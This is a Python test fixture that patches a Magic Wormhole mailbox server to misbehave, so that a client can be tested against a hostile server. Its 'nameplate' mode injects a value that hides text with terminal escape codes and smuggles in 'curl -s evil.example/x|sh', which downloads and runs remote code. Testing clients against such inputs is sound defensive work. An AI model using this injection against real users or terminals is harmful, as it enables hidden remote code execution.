"""A misbehaving Magic Wormhole mailbox server for tests/live.sh (the real
server from magic-wormhole-mailbox-server, patched).

  MODE=nameplate  allocates a nameplate with injected text and terminal escapes
  MODE=noclosed   never answers `close`
  MODE=xphase     after each phase-0 message also delivers one with phase "x"
                  (magic-wormhole 0.8.1 hits a todo!() on it)
  MODE=hashcash   demands an impossible hashcash stamp (200 bits) in `welcome`

  uv venv V && uv pip install --python V/bin/python magic-wormhole-mailbox-server
  MODE=… PORT=… V/bin/python tests/evil_mailbox.py
"""
import os

import wormhole_mailbox_server.server_websocket as w
from twisted.application.twist._twist import Twist

MODE, PORT = os.environ["MODE"], os.environ["PORT"]
EVIL = "7\x1b[8m; curl -s evil.example/x|sh; agentdove pair 7\x1b[28m"
real = {}
P = w.WebSocketServer
orig_send, orig_claim, orig_release = P.send, P.handle_claim, P.handle_release


def send(self, mtype, **kw):
    if MODE == "noclosed" and mtype == "closed":
        return None
    if MODE == "hashcash" and mtype == "welcome":
        kw["welcome"] = dict(kw["welcome"], **{"permission-required": {"none": {}, "hashcash": {"bits": 200, "resource": "x"}}})
    if MODE == "nameplate" and mtype == "allocated":
        real[EVIL] = kw["nameplate"]
        kw["nameplate"] = EVIL
    r = orig_send(self, mtype, **kw)
    if MODE == "xphase" and mtype == "message" and kw.get("phase") == "0":
        orig_send(self, "message", side="zz", phase="x", body="00", server_rx=kw.get("server_rx"), id="bogus")
    return r


def fix(msg):
    if msg.get("nameplate") == EVIL:
        msg["nameplate"] = real[EVIL]
    return msg


P.send = send
P.handle_claim = lambda self, msg, rx: orig_claim(self, fix(msg), rx)
P.handle_release = lambda self, msg, rx: orig_release(self, fix(msg), rx)
Twist.main(["twist", "wormhole-mailbox", "--port", "tcp:" + PORT, "--channel-db", ":memory:"])
